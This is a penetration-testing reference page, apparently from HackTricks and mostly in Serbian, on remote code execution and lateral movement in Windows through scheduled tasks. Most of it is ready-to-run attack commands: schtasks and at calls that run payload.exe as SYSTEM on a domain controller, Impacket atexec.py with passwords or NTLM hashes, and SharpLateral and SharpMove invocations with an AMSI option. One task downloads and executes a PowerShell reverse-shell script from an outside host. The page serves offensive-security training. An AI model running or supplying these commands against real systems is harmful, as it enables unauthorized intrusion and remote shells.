# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Kako funkcioniše

Уз административни приступ Windows хосту, оператер може да креира и покрене заказани задатак на даљину. Опција `/S` бира удаљени хост, `/U` и `/P` задају акредитиве за креирање задатка када је то потребно, а `/RU` бира налог под којим се задатак извршава. Команда наведена уз `/TR` мора да постоји на удаљеном систему.<sup>[[1]](#references)</sup>

Старија команда `at` такође може да закаже команду на удаљеном хосту када је покренута услуга Schedule. Заказане послове извршава под налогом услуге, који је обично `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Креирајте задатак, а затим га покрените:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Na primer:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

За задатак који се понавља сваке недеље, користите важећи недељни распоред и изричито наведите дан:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Радња задатка може и директно да покрене PowerShell. Следећи пример из лабораторијског окружења преузима и покреће скрипту; поставите корисни терет искључиво на инфраструктуру за коју имате овлашћење за процену:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket-ов `atexec.py` аутоматизује удаљено извршавање команди преко услуге Task Scheduler и подржава потврду идентитета лозинком, NTLM хешом или Kerberos-ом.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` преко SMB-а

Izvršavajte komande putem Planera zadataka (koristeći _\pipe\atsvc_ preko SMB-a).\
U **kali** se nalazi u /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral i SharpMove

SharpLateral нуди начин извршавања помоћу заказаног задатка:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove нуди другу имплементацију Task Scheduler-а:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Више информација о [**коришћењу schtasks са сребрним тикетима потражите овде**](../active-directory-methodology/silver-ticket.md#host).

Уклоните тестне задатке након употребе:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Microsoft Learn - креирање помоћу schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - команда `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
